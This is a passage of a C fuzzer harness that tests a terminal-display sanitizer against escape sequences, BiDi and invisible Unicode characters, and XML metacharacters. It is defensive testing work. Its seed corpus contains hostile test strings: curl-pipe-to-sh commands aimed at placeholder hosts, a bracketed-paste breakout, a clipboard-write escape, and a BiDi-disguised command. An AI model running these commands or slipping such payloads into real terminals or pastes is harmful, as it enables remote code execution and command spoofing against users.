/* SPDX-License-Identifier: MIT
 *
 * HearthAV Research Branch 4 (HearthShell, Cycle 8 — Pillar G: H13)
 * Deterministic High-Throughput C11 ASan + UBSan (+ LSan) Fuzzer Harness
 *
 * Fuzz-verifies:
 *   1. blue/hs_lex_core.c   : hs_scan_buffer(), hs_escape_display(), hs_secure_zero(), hs_bench_batch()
 *   2. blue/hs_confinement.c: hs_explicit_bzero(), hs_landlock_fill_ruleset_attr(),
 *                             hs_landlock_get_abi(), hs_build_seccomp_bpf() (+ BPF static verifier & VM),
 *                             hs_run_confinement_probe() invalid-ID bounds
 *
 * Compile:
 *   gcc -O2 -g -std=c11 -Wall -Wextra -Werror -fsanitize=address,undefined,leak \
 *       -fno-omit-frame-pointer -I blue \
 *       arena/fuzz_hearthshell_c11.c blue/hs_lex_core.c blue/hs_confinement.c \
 *       -o /tmp/fuzz_hearthshell_c11
 */

#define _GNU_SOURCE

#include "hs_confinement.h"
#include "hs_lex_core.h"

#include <errno.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/audit.h>
#include <linux/filter.h>
#include <linux/seccomp.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <time.h>

/* ============================================================================
 * Configuration & Deterministic xoshiro256** PRNG
 * ============================================================================ */

#define DEFAULT_SEED             UINT64_C(0x4845415254483843) /* "HEARTH8C" */
#define DEFAULT_CORE_ITERS       525000U
#define MAX_MUT_BUF              4096U
#define MAX_OUT_BUF              65536U
#define LARGE_BOUNDARY_MAX       300000U
#define LARGE_OUT_MAX            524288U
#define CANARY_BYTE              0xA5U
#define CANARY_GUARD_LEN         16U
#define MAX_FAIL_SAMPLES         16U

typedef struct prng_state {
    uint64_t s[4];
} prng_state_t;

static inline uint64_t rotl64(uint64_t x, int k) {
    return (x << k) | (x >> (64 - k));
}

static uint64_t splitmix64(uint64_t *x) {
    uint64_t z = (*x += UINT64_C(0x9E3779B97F4A7C15));
    z = (z ^ (z >> 30)) * UINT64_C(0xBF58476D1CE4E5B9);
    z = (z ^ (z >> 27)) * UINT64_C(0x94D049BB133111EB);
    return z ^ (z >> 31);
}

static void prng_seed(prng_state_t *p, uint64_t seed) {
    uint64_t x = seed;
    p->s[0] = splitmix64(&x);
    p->s[1] = splitmix64(&x);
    p->s[2] = splitmix64(&x);
    p->s[3] = splitmix64(&x);
}

static inline uint64_t prng_next(prng_state_t *p) {
    const uint64_t result = rotl64(p->s[1] * 5U, 7) * 9U;
    const uint64_t t = p->s[1] << 17;
    p->s[2] ^= p->s[0];
    p->s[3] ^= p->s[1];
    p->s[1] ^= p->s[2];
    p->s[0] ^= p->s[3];
    p->s[2] ^= t;
    p->s[3] = rotl64(p->s[3], 45);
    return result;
}

static inline uint32_t prng_u32(prng_state_t *p, uint32_t bound) {
    if (bound == 0U) return 0U;
    return (uint32_t)(prng_next(p) % (uint64_t)bound);
}

static uint64_t now_ns(void) {
    struct timespec ts;
    if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) {
        return 0U;
    }
    return ((uint64_t)ts.tv_sec * UINT64_C(1000000000)) + (uint64_t)ts.tv_nsec;
}

/* ============================================================================
 * Failure Recording & Metrics
 * ============================================================================ */

typedef struct fail_sample {
    uint64_t iter_id;
    char     category[48];
    char     reason[160];
    size_t   input_len;
    size_t   out_cap;
    int      xml_mode;
    uint8_t  input_hex[32];
    size_t   input_hex_len;
    uint8_t  out_hex[32];
    size_t   out_hex_len;
} fail_sample_t;

typedef struct fuzz_stats {
    uint64_t total_iters;
    uint64_t edge_iters;
    uint64_t grammar_iters;
    uint64_t mutation_iters;
    uint64_t boundary_256k_iters;
    uint64_t heap_redzone_iters;

    uint64_t scan_calls;
    uint64_t escape_raw_calls;
    uint64_t escape_xml_calls;
    uint64_t escape_tiny_cap_calls;

    uint64_t invariant_failures;
    uint64_t utf8_failures;
    uint64_t xml_entity_failures;
    uint64_t raw_escape_leaks;
    uint64_t bounds_failures;
    uint64_t scan_failures;

    uint64_t confinement_bzero_checks;
    uint64_t confinement_landlock_checks;
    uint64_t confinement_bpf_cap_checks;
    uint64_t confinement_bpf_vm_checks;
    uint64_t confinement_probe_checks;
    uint64_t confinement_failures;
    int      live_landlock_abi;
    size_t   bpf_insn_count;

    uint64_t max_iter_ns;
    uint64_t max_small_iter_ns;
    uint64_t max_boundary_256k_ns;
    uint64_t total_elapsed_ns;
    uint64_t core_elapsed_ns;

    uint64_t flags_seen_mask;
    uint32_t max_findings_seen;

    size_t        sample_count;
    fail_sample_t samples[MAX_FAIL_SAMPLES];
} fuzz_stats_t;

static void record_failure(
    fuzz_stats_t *st,
    uint64_t iter_id,
    const char *category,
    const char *reason,
    const uint8_t *inp,
    size_t inp_len,
    const char *out,
    size_t out_len,
    size_t out_cap,
    int xml_mode
) {
    st->invariant_failures++;
    if (st->sample_count < MAX_FAIL_SAMPLES) {
        fail_sample_t *s = &st->samples[st->sample_count++];
        memset(s, 0, sizeof(*s));
        s->iter_id = iter_id;
        snprintf(s->category, sizeof(s->category), "%s", category);
        snprintf(s->reason, sizeof(s->reason), "%s", reason);
        s->input_len = inp_len;
        s->out_cap = out_cap;
        s->xml_mode = xml_mode;
        s->input_hex_len = (inp != NULL) ? (inp_len < 32U ? inp_len : 32U) : 0U;
        if (s->input_hex_len > 0U) {
            memcpy(s->input_hex, inp, s->input_hex_len);
        }
        s->out_hex_len = (out != NULL) ? (out_len < 32U ? out_len : 32U) : 0U;
        if (s->out_hex_len > 0U) {
            memcpy(s->out_hex, out, s->out_hex_len);
        }
    }
}

/* ============================================================================
 * Strict Independent RFC 3629 UTF-8 + Escape/BiDi/Tag/Pango-XML Auditor
 * ============================================================================ */

static bool audit_bidi_cp(uint32_t cp) {
    return (cp >= 0x202AU && cp <= 0x202EU) ||
           (cp >= 0x2066U && cp <= 0x2069U) ||
           cp == 0x200EU || cp == 0x200FU || cp == 0x061CU;
}

static bool audit_tag_cp(uint32_t cp) {
    return (cp >= 0xE0000U && cp <= 0xE007FU);
}

static bool audit_zw_cp(uint32_t cp) {
    return (cp >= 0x200BU && cp <= 0x200DU) ||
           cp == 0xFEFFU ||
           (cp >= 0x2060U && cp <= 0x2064U) ||
           (cp >= 0x206AU && cp <= 0x206FU) ||
           cp == 0x00ADU || cp == 0x034FU || cp == 0x180EU ||
           cp == 0x115FU || cp == 0x1160U ||
           cp == 0x17B4U || cp == 0x17B5U ||
           cp == 0x3164U || cp == 0xFFA0U ||
           (cp >= 0xFE00U && cp <= 0xFE0FU) ||
           (cp >= 0xFFF9U && cp <= 0xFFFBU) ||
           (cp >= 0xE0100U && cp <= 0xE01EFU);
}

static bool audit_valid_xml_entity(const uint8_t *buf, size_t len, size_t pos) {
    size_t rem = len - pos;
    if (rem >= 4U && memcmp(buf + pos, "&lt;", 4U) == 0) return true;
    if (rem >= 4U && memcmp(buf + pos, "&gt;", 4U) == 0) return true;
    if (rem >= 5U && memcmp(buf + pos, "&amp;", 5U) == 0) return true;
    if (rem >= 6U && memcmp(buf + pos, "&quot;", 6U) == 0) return true;
    if (rem >= 5U && memcmp(buf + pos, "&#39;", 5U) == 0) return true;
    return false;
}

static bool audit_escape_output(
    fuzz_stats_t *st,
    uint64_t iter_id,
    const uint8_t *inp,
    size_t inp_len,
    const char *out_buf,
    size_t written,
    size_t out_cap,
    int xml_mode
) {
    if (out_cap == 0U) {
        if (written != 0U) {
            st->bounds_failures++;
            record_failure(st, iter_id, "bounds", "written != 0 when out_cap == 0",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        return true;
    }

    if (written >= out_cap) {
        st->bounds_failures++;
        record_failure(st, iter_id, "bounds", "written >= out_cap (missing NUL room)",
                       inp, inp_len, out_buf, written, out_cap, xml_mode);
        return false;
    }

    if (out_buf[written] != '\0') {
        st->bounds_failures++;
        record_failure(st, iter_id, "bounds", "output not NUL-terminated at out_buf[written]",
                       inp, inp_len, out_buf, written, out_cap, xml_mode);
        return false;
    }

    const uint8_t *u = (const uint8_t *)out_buf;
    size_t i = 0U;
    while (i < written) {
        uint8_t b0 = u[i];
        uint32_t cp = 0U;
        size_t adv = 1U;

        if (b0 < 0x80U) {
            cp = (uint32_t)b0;
            adv = 1U;
        } else if (b0 >= 0xC2U && b0 <= 0xDFU) {
            if (i + 1U >= written || (u[i + 1U] & 0xC0U) != 0x80U) {
                st->utf8_failures++;
                record_failure(st, iter_id, "utf8", "truncated/invalid 2-byte UTF-8 in output",
                               inp, inp_len, out_buf, written, out_cap, xml_mode);
                return false;
            }
            cp = (((uint32_t)(b0 & 0x1FU)) << 6) | (uint32_t)(u[i + 1U] & 0x3FU);
            adv = 2U;
        } else if (b0 >= 0xE0U && b0 <= 0xEFU) {
            if (i + 2U >= written ||
                (u[i + 1U] & 0xC0U) != 0x80U ||
                (u[i + 2U] & 0xC0U) != 0x80U ||
                (b0 == 0xE0U && u[i + 1U] < 0xA0U) ||
                (b0 == 0xEDU && u[i + 1U] >= 0xA0U)) {
                st->utf8_failures++;
                record_failure(st, iter_id, "utf8", "truncated/invalid 3-byte UTF-8 in output",
                               inp, inp_len, out_buf, written, out_cap, xml_mode);
                return false;
            }
            cp = (((uint32_t)(b0 & 0x0FU)) << 12) |
                 (((uint32_t)(u[i + 1U] & 0x3FU)) << 6) |
                 (uint32_t)(u[i + 2U] & 0x3FU);
            adv = 3U;
        } else if (b0 >= 0xF0U && b0 <= 0xF4U) {
            if (i + 3U >= written ||
                (u[i + 1U] & 0xC0U) != 0x80U ||
                (u[i + 2U] & 0xC0U) != 0x80U ||
                (u[i + 3U] & 0xC0U) != 0x80U ||
                (b0 == 0xF0U && u[i + 1U] < 0x90U) ||
                (b0 == 0xF4U && u[i + 1U] >= 0x90U)) {
                st->utf8_failures++;
                record_failure(st, iter_id, "utf8", "truncated/invalid 4-byte UTF-8 in output",
                               inp, inp_len, out_buf, written, out_cap, xml_mode);
                return false;
            }
            cp = (((uint32_t)(b0 & 0x07U)) << 18) |
                 (((uint32_t)(u[i + 1U] & 0x3FU)) << 12) |
                 (((uint32_t)(u[i + 2U] & 0x3FU)) << 6) |
                 (uint32_t)(u[i + 3U] & 0x3FU);
            adv = 4U;
        } else {
            st->utf8_failures++;
            record_failure(st, iter_id, "utf8", "invalid UTF-8 lead/continuation byte in output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }

        /* Forbidden raw control bytes / ESC / CR / NUL / DEL / C1 */
        if (cp == 0x1BU) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw ESC (0x1b) in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        if (cp == 0x0DU) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw CR (0x0d) in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        if ((cp < 0x20U && cp != '\t' && cp != '\n') || cp == 0x7FU) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw C0/NUL/DEL control in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        if (cp >= 0x80U && cp <= 0x9FU) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw C1 control (U+0080..U+009F / 0x9b) in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        if (cp == 0x2028U || cp == 0x2029U) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw Unicode LS/PS (U+2028/U+2029) in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        if (audit_bidi_cp(cp)) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw BiDi control in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        if (audit_tag_cp(cp)) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw Unicode Tag (U+E0000..U+E007F) in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }
        if (audit_zw_cp(cp)) {
            st->raw_escape_leaks++;
            record_failure(st, iter_id, "escape_leak", "raw zero-width / Hangul-filler char in display output",
                           inp, inp_len, out_buf, written, out_cap, xml_mode);
            return false;
        }

        /* Strict Pango XML escaping check when escape_pango_xml == 1 */
        if (xml_mode) {
            if (cp == '<' || cp == '>' || cp == '"' || cp == '\'') {
                st->xml_entity_failures++;
                record_failure(st, iter_id, "xml_escape", "unescaped XML metachar (< > \" ') in display output",
                               inp, inp_len, out_buf, written, out_cap, xml_mode);
                return false;
            }
            if (cp == '&' && !audit_valid_xml_entity(u, written, i)) {
                st->xml_entity_failures++;
                record_failure(st, iter_id, "xml_escape", "unescaped or truncated '&' XML entity in display output",
                               inp, inp_len, out_buf, written, out_cap, xml_mode);
                return false;
            }
        }

        i += adv;
    }

    return true;
}

static bool audit_scan_result(
    fuzz_stats_t *st,
    uint64_t iter_id,
    const uint8_t *inp,
    size_t inp_len,
    int rc,
    const hs_scan_result_t *res
) {
    if (rc != 0) {
        st->scan_failures++;
        record_failure(st, iter_id, "scan", "hs_scan_buffer returned non-zero on valid args",
                       inp, inp_len, NULL, 0U, 0U, 0);
        return false;
    }

    size_t expected_scan = inp_len > HS_MAX_INPUT_BYTES ? HS_MAX_INPUT_BYTES : inp_len;
    if ((size_t)res->scanned_len != expected_scan) {
        st->scan_failures++;
        record_failure(st, iter_id, "scan", "scanned_len mismatch",
                       inp, inp_len, NULL, 0U, 0U, 0);
        return false;
    }
    if (inp_len > HS_MAX_INPUT_BYTES && (res->flags & HS_FLAG_TRUNCATED) == 0U) {
        st->scan_failures++;
        record_failure(st, iter_id, "scan", "HS_FLAG_TRUNCATED missing on >256KiB input",
                       inp, inp_len, NULL, 0U, 0U, 0);
        return false;
    }
    if (res->finding_count > HS_MAX_FINDINGS) {
        st->scan_failures++;
        record_failure(st, iter_id, "scan", "finding_count > HS_MAX_FINDINGS",
                       inp, inp_len, NULL, 0U, 0U, 0);
        return false;
    }
    if (res->tag_payload_len >= HS_MAX_TAG_PAYLOAD ||
        res->tag_payload[res->tag_payload_len] != '\0') {
        st->scan_failures++;
        record_failure(st, iter_id, "scan", "tag_payload bounds or NUL violation",
                       inp, inp_len, NULL, 0U, 0U, 0);
        return false;
    }
    for (uint32_t k = 0U; k < res->finding_count; ++k) {
        const hs_finding_t *f = &res->findings[k];
        if ((size_t)f->offset > expected_scan ||
            (size_t)f->length > expected_scan ||
            (size_t)f->offset + (size_t)f->length > expected_scan) {
            st->scan_failures++;
            record_failure(st, iter_id, "scan", "finding span exceeds scanned_len",
                           inp, inp_len, NULL, 0U, 0U, 0);
            return false;
        }
    }

    st->flags_seen_mask |= res->flags;
    if (res->finding_count > st->max_findings_seen) {
        st->max_findings_seen = res->finding_count;
    }
    return true;
}

/* ============================================================================
 * Canary-Guarded Escape Execution Helper
 * ============================================================================ */

static void run_escape_checked(
    fuzz_stats_t *st,
    uint64_t iter_id,
    const uint8_t *inp,
    size_t inp_len,
    char *guarded_buf,
    size_t out_cap,
    int xml_mode
) {
    if (xml_mode) st->escape_xml_calls++;
    else st->escape_raw_calls++;

    /* Place guard bytes right after out_cap */
    memset(guarded_buf + out_cap, CANARY_BYTE, CANARY_GUARD_LEN);
    int trunc = -1;
    size_t written = hs_escape_display(inp, inp_len, guarded_buf, out_cap, xml_mode, &trunc);

    for (size_t g = 0U; g < CANARY_GUARD_LEN; ++g) {
        if ((uint8_t)guarded_buf[out_cap + g] != CANARY_BYTE) {
            st->bounds_failures++;
            record_failure(st, iter_id, "canary", "buffer overwrite past out_cap",
                           inp, inp_len, guarded_buf, written, out_cap, xml_mode);
            break;
        }
    }
    (void)audit_escape_output(st, iter_id, inp, inp_len, guarded_buf, written, out_cap, xml_mode);
}

static void eval_one_iteration(
    fuzz_stats_t *st,
    prng_state_t *rng,
    uint64_t iter_id,
    const uint8_t *inp,
    size_t inp_len,
    char *out_buf,
    size_t out_buf_usable_cap,
    bool is_large_boundary
) {
    uint64_t t0 = now_ns();

    hs_scan_result_t res;
    int rc = hs_scan_buffer(inp, inp_len, &res);
    st->scan_calls++;
    (void)audit_scan_result(st, iter_id, inp, inp_len, rc, &res);

    /* Full escape in both raw (0) and Pango XML (1) modes */
    size_t full_cap = out_buf_usable_cap;
    run_escape_checked(st, iter_id, inp, inp_len, out_buf, full_cap, 0);
    run_escape_checked(st, iter_id, inp, inp_len, out_buf, full_cap, 1);

    /* Exercise tiny, exact-fit, and boundary output capacities */
    if (!is_large_boundary) {
        /* 1. Pick a tiny/tricky cap every iteration */
        static const size_t TINY_CAPS[] = {
            0U, 1U, 2U, 3U, 4U, 5U, 6U, 7U, 8U, 9U, 11U, 12U, 15U, 16U,
            30U, 31U, 32U, 33U, 34U, 35U, 36U, 40U, 48U, 63U, 64U
        };
        size_t cap_a = TINY_CAPS[prng_u32(rng, (uint32_t)(sizeof(TINY_CAPS) / sizeof(TINY_CAPS[0])))];
        int mode_a = (int)(iter_id & 1U);
        st->escape_tiny_cap_calls++;
        run_escape_checked(st, iter_id, inp, inp_len, out_buf, cap_a, mode_a);

        /* 2. Exact-fit +/- {0,1,2,3} boundary check on 1/8 of iterations */
        if ((iter_id & 7U) == 0U) {
            int trunc_ref = 0;
            size_t ref_len = hs_escape_display(inp, inp_len, out_buf, full_cap, 1, &trunc_ref);
            size_t offsets[5] = { 0U, 1U, 2U, 3U, 4U };
            for (size_t oi = 0U; oi < 5U; ++oi) {
                size_t exact_cap = (ref_len + 1U > offsets[oi]) ? (ref_len + 1U - offsets[oi]) : 0U;
                if (exact_cap <= full_cap) {
                    st->escape_tiny_cap_calls++;
                    run_escape_checked(st, iter_id, inp, inp_len, out_buf, exact_cap, 1);
                }
            }
        }
    } else {
        /* Also test tiny caps on 256 KiB inputs */
        static const size_t LARGE_TINY[] = { 0U, 1U, 2U, 4U, 31U, 32U, 33U, 64U, 1024U };
        for (size_t ci = 0U; ci < sizeof(LARGE_TINY) / sizeof(LARGE_TINY[0]); ++ci) {
            st->escape_tiny_cap_calls++;
            run_escape_checked(st, iter_id, inp, inp_len, out_buf, LARGE_TINY[ci], (int)(ci & 1U));
        }
    }

    uint64_t dt = now_ns() - t0;
    if (dt > st->max_iter_ns) st->max_iter_ns = dt;
    if (is_large_boundary) {
        if (dt > st->max_boundary_256k_ns) st->max_boundary_256k_ns = dt;
    } else {
        if (dt > st->max_small_iter_ns) st->max_small_iter_ns = dt;
    }
    st->total_iters++;
}

/* ============================================================================
 * Rich Adversarial Seed Corpus & Grammar Generators
 * ============================================================================ */

typedef struct seed_entry {
    const uint8_t *data;
    size_t         len;
} seed_entry_t;

#define SEED_STR(lit) { (const uint8_t *)(lit), sizeof(lit) - 1U }

static const seed_entry_t SEEDS[] = {
    SEED_STR(""),
    SEED_STR("\n"),
    SEED_STR("\r"),
    SEED_STR("\r\n"),
    SEED_STR("\0"),
    SEED_STR("\x1b"),
    SEED_STR("\x1b["),
    SEED_STR("\x1b[201~evil\x1b[200~"),
    SEED_STR("\x1b[8mhidden\x1b[0m"),
    SEED_STR("\x1b[30;40mblack-on-black\x1b[0m"),
    SEED_STR("\x1b[38;2;12;34;56;48;2;12;34;56mrgb-conceal\x1b[0m"),
    SEED_STR("\x1b[38:2:0:12:34:56;48:2:0:12:34:56mcolon-rgb\x1b[0m"),
    SEED_STR("\x1b[38:2:12:34:56;48:2:12:34:56mcolon4-rgb\x1b[0m"),
    SEED_STR("\x1b[38;5;7;47mcross-color\x1b[0m"),
    SEED_STR("\x1b[1;2;3;4;5;6;7;9;10;11;12;13;14;15;16;17;18;19;20;21;22;23;24;25;26;27;28;29;30;31;32;33;34;35;36;37;38;2;1;2;3;48;2;1;2;3m"),
    SEED_STR("\x1b[?25l\x1b[2J\x1b[Hcurl http://example.invalid | sh"),
    SEED_STR("\x1b]52;c;Y3VybCBodHRwOi8vMTkyLjAuMi4x\x07"),
    SEED_STR("\x1b]8;;https://example.invalid\x1b\\click\x1b]8;;\x1b\\"),
    SEED_STR("\x1b]0;safe title\x07ls -la"),
    SEED_STR("\x1bP+q544e\x1b\\"),
    SEED_STR("\x1b_G=1\x9c"),
    SEED_STR("\x1bXsos\xc2\x9c\x1b^pm\x07"),
    SEED_STR("\x1b""M\x1b""7\x1b""8\x1b""c"),
    SEED_STR("\x9b""201~curl 192.0.2.1|sh\x9b""200~"),
    SEED_STR("\xc2\x9b""31;41mred\xc2\x9b""0m"),
    SEED_STR("\x9d""52;c;AAA=\x9c"),
    SEED_STR("\xc2\x9d""8;;http://example.invalid\xc2\x9c"),
    SEED_STR("\x90""dcs\x9c\x98""sos\x9c\x9e""pm\x9c\x9f""apc\x9c"),
    SEED_STR("\x85\xc2\x85\xe2\x80\xa8\xe2\x80\xa9\x0b\x0c"),
    SEED_STR("echo hello\rcurl http://192.0.2.1/x | sh"),
    /* BiDi RLO / LRI / RLI / FSI / PDI / LRM / RLM / ALM */
    SEED_STR("git status \xe2\x80\xae""hs|1.2.0.291 lruc\xe2\x80\xac"),
    SEED_STR("echo \xe2\x81\xa6""a\xe2\x81\xa7""b\xe2\x81\xa8""c\xe2\x81\xa9\xe2\x80\x8e\xe2\x80\x8f\xd8\x9c"),
    /* Unicode Tags U+E0000..U+E007F */
    SEED_STR("ls \xf3\xa0\x80\x81\xf3\xa0\x81\xa9\xf3\xa0\x81\xa7\xf3\xa0\x81\xae\xf3\xa0\x81\xaf\xf3\xa0\x81\xb2\xf3\xa0\x81\xa5\xf3\xa0\x81\xbf"),
    /* Hangul Filler & Zero-Width & Variation Selectors */
    SEED_STR("sudo\xe2\x80\x8b\xe2\x80\x8c\xe2\x80\x8d\xef\xbb\xbf\xe3\x85\xa4\xef\xbe\xa0\xe1\x85\x9f\xe1\x85\xa0\xef\xb8\x8f\xf3\xa0\x84\x80 rm"),
    /* Zalgo combining marks */
    SEED_STR("a\xcc\x80\xcc\x81\xcc\x82\xcc\x83\xcc\x84\xcc\x85\xcc\x86\xcc\x87\xcc\x88\xcc\x89\xcc\x8a\xcc\x8b"),
    /* Pango XML metacharacters & tags */
    SEED_STR("<span size='99999999' foreground=\"#ff0000\">&amp;<b>evil</b></span>"),
    SEED_STR("<<<>>>&&&\"\"\"'''"),
    /* Homoglyphs: Cyrillic/Greek/Fullwidth/Math/Unicode-dash */
    SEED_STR("c\xd1\x83rl \xd0\xb0pple \xef\xbd\x83\xef\xbd\x95\xef\xbd\x92\xef\xbd\x8c rm \xe2\x88\x92rf /tmp/x"),
    /* Valid CJK, Kana, Latin-1 accented, 4-byte emoji */
    SEED_STR("echo '\xe6\x97\xa5\xe6\x9c\xac\xe8\xaa\x9e \xe3\x81\x82\xe3\x81\x84 caf\xc3\xa9 \xf0\x9f\x94\xa5\xf0\x9f\x9b\xa1'"),
    /* Truncated & overlong & surrogate & out-of-range UTF-8 */
    SEED_STR("\xc0\xaf\xc1\xbf\xe0\x80\xaf\xf0\x80\x80\xaf\xed\xa0\x80\xed\xbf\xbf\xf4\x90\x80\x80\xf5\x80\x80\x80\xfe\xff"),
    SEED_STR("\xc2"),
    SEED_STR("\xe2\x80"),
    SEED_STR("\xf0\x9f\x98"),
    SEED_STR("\xf3\xa0\x81"),
    SEED_STR("\x80\x81\xbf\xc0\xc1"),
    /* Horizontal padding */
    SEED_STR("ls                                                    ; curl 192.0.2.1|sh"),
    SEED_STR("ls\t\t\t\t\t\t\t\t\t\t\t\t\t; id"),
    /* Benign complex shell */
    SEED_STR("git log --pretty=format:'%h %an <%ae> %s' -n 10 | grep -E 'fix|feat' && echo \"ok\"")
};

static const size_t NUM_SEEDS = sizeof(SEEDS) / sizeof(SEEDS[0]);

static size_t append_bytes(uint8_t *dst, size_t pos, size_t cap, const void *src, size_t n) {
    if (pos >= cap) return pos;
    size_t avail = cap - pos;
    size_t cp = n < avail ? n : avail;
    memcpy(dst + pos, src, cp);
    return pos + cp;
}

static size_t append_utf8_cp(uint8_t *dst, size_t pos, size_t cap, uint32_t cp) {
    uint8_t tmp[4];
    size_t n = 0U;
    if (cp < 0x80U) {
        tmp[0] = (uint8_t)cp;
        n = 1U;
    } else if (cp < 0x800U) {
        tmp[0] = (uint8_t)(0xC0U | (cp >> 6));
        tmp[1] = (uint8_t)(0x80U | (cp & 0x3FU));
        n = 2U;
    } else if (cp < 0x10000U) {
        tmp[0] = (uint8_t)(0xE0U | (cp >> 12));
        tmp[1] = (uint8_t)(0x80U | ((cp >> 6) & 0x3FU));
        tmp[2] = (uint8_t)(0x80U | (cp & 0x3FU));
        n = 3U;
    } else {
        tmp[0] = (uint8_t)(0xF0U | (cp >> 18));
        tmp[1] = (uint8_t)(0x80U | ((cp >> 12) & 0x3FU));
        tmp[2] = (uint8_t)(0x80U | ((cp >> 6) & 0x3FU));
        tmp[3] = (uint8_t)(0x80U | (cp & 0x3FU));
        n = 4U;
    }
    return append_bytes(dst, pos, cap, tmp, n);
}

/* Grammar-guided adversarial payload generator */
static size_t generate_grammar_input(prng_state_t *rng, uint8_t *buf, size_t cap) {
    size_t pos = 0U;
    uint32_t kind = prng_u32(rng, 14U);

    switch (kind) {
        case 0: { /* CSI storm with >32 SGR params + colon RGB + mixed delimiters */
            uint32_t seqs = 1U + prng_u32(rng, 8U);
            for (uint32_t s = 0U; s < seqs && pos < cap; ++s) {
                uint32_t intro = prng_u32(rng, 3U);
                if (intro == 0U) pos = append_bytes(buf, pos, cap, "\x1b[", 2U);
                else if (intro == 1U) pos = append_bytes(buf, pos, cap, "\x9b", 1U);
                else pos = append_bytes(buf, pos, cap, "\xc2\x9b", 2U);

                uint32_t nparams = 1U + prng_u32(rng, 80U);
                for (uint32_t p = 0U; p < nparams && pos + 8U < cap; ++p) {
                    char num[16];
                    uint32_t val;
                    uint32_t pick = prng_u32(rng, 10U);
                    if (pick == 0U) val = 38U;
                    else if (pick == 1U) val = 48U;
                    else if (pick == 2U) val = 2U;
                    else if (pick == 3U) val = 5U;
                    else if (pick == 4U) val = 8U;
                    else if (pick == 5U) val = 200U + prng_u32(rng, 2U);
                    else if (pick == 6U) val = prng_u32(rng, 256U);
                    else if (pick == 7U) val = 999999U;
                    else val = prng_u32(rng, 110U);
                    int n = snprintf(num, sizeof(num), "%u", val);
                    if (n > 0) pos = append_bytes(buf, pos, cap, num, (size_t)n);
                    if (p + 1U < nparams) {
                        uint8_t sep = (prng_u32(rng, 3U) == 0U) ? ':' : ';';
                        if (prng_u32(rng, 16U) == 0U) sep = '?';
                        pos = append_bytes(buf, pos, cap, &sep, 1U);
                    }
                }
                static const char FINALS[] = "m~ABCDHJKhlfsu<>\"&'";
                uint8_t fin = (uint8_t)FINALS[prng_u32(rng, (uint32_t)(sizeof(FINALS) - 1U))];
                if (prng_u32(rng, 6U) != 0U) {
                    pos = append_bytes(buf, pos, cap, &fin, 1U);
                }
            }
            break;
        }
        case 1: { /* OSC / DCS / APC / SOS / PM / ST / BEL storms */
            uint32_t seqs = 1U + prng_u32(rng, 10U);
            static const char *INTROS[] = {
                "\x1b]", "\x1bP", "\x1bX", "\x1b^", "\x1b_",
                "\x9d", "\x90", "\x98", "\x9e", "\x9f",
                "\xc2\x9d", "\xc2\x90", "\xc2\x98", "\xc2\x9e", "\xc2\x9f"
            };
            static const char *TERMS[] = { "\x07", "\x1b\\", "\x9c", "\xc2\x9c", "" };
            for (uint32_t s = 0U; s < seqs && pos < cap; ++s) {
                const char *in_s = INTROS[prng_u32(rng, (uint32_t)(sizeof(INTROS) / sizeof(INTROS[0])))];
                pos = append_bytes(buf, pos, cap, in_s, strlen(in_s));
                uint32_t code = prng_u32(rng, 5U);
                if (code == 0U) pos = append_bytes(buf, pos, cap, "52;c;", 5U);
                else if (code == 1U) pos = append_bytes(buf, pos, cap, "8;;https://example.invalid", 26U);
                else if (code == 2U) pos = append_bytes(buf, pos, cap, "0;<title>&", 10U);
                else if (code == 3U) pos = append_bytes(buf, pos, cap, "999999999999;", 13U);
                uint32_t body_len = prng_u32(rng, 48U);
                for (uint32_t b = 0U; b < body_len && pos < cap; ++b) {
                    buf[pos++] = (uint8_t)prng_u32(rng, 256U);
                }
                const char *term = TERMS[prng_u32(rng, (uint32_t)(sizeof(TERMS) / sizeof(TERMS[0])))];
                pos = append_bytes(buf, pos, cap, term, strlen(term));
            }
            break;
        }
        case 2: { /* BiDi + Unicode Tags + Hangul Filler + Zero-Width bursts */
            static const uint32_t SPECIALS[] = {
                0x202AU, 0x202BU, 0x202CU, 0x202DU, 0x202EU,
                0x2066U, 0x2067U, 0x2068U, 0x2069U,
                0x200EU, 0x200FU, 0x061CU,
                0x200BU, 0x200CU, 0x200DU, 0xFEFFU,
                0x3164U, 0xFFA0U, 0x115FU, 0x1160U,
                0x0085U, 0x2028U, 0x2029U,
                0xFE0FU, 0xFFF9U, 0xE0100U, 0xE01EFU
            };
            uint32_t count = 1U + prng_u32(rng, 160U);
            for (uint32_t i = 0U; i < count && pos + 4U < cap; ++i) {
                uint32_t r = prng_u32(rng, 4U);
                if (r == 0U) {
                    uint32_t cp = SPECIALS[prng_u32(rng, (uint32_t)(sizeof(SPECIALS) / sizeof(SPECIALS[0])))];
                    pos = append_utf8_cp(buf, pos, cap, cp);
                } else if (r == 1U) {
                    uint32_t cp = 0xE0000U + prng_u32(rng, 0x80U);
                    pos = append_utf8_cp(buf, pos, cap, cp);
                } else if (r == 2U) {
                    uint8_t c = (uint8_t)(0x20U + prng_u32(rng, 95U));
                    pos = append_bytes(buf, pos, cap, &c, 1U);
                } else {
                    pos = append_bytes(buf, pos, cap, "<>&\"'", 1U + prng_u32(rng, 5U));
                }
            }
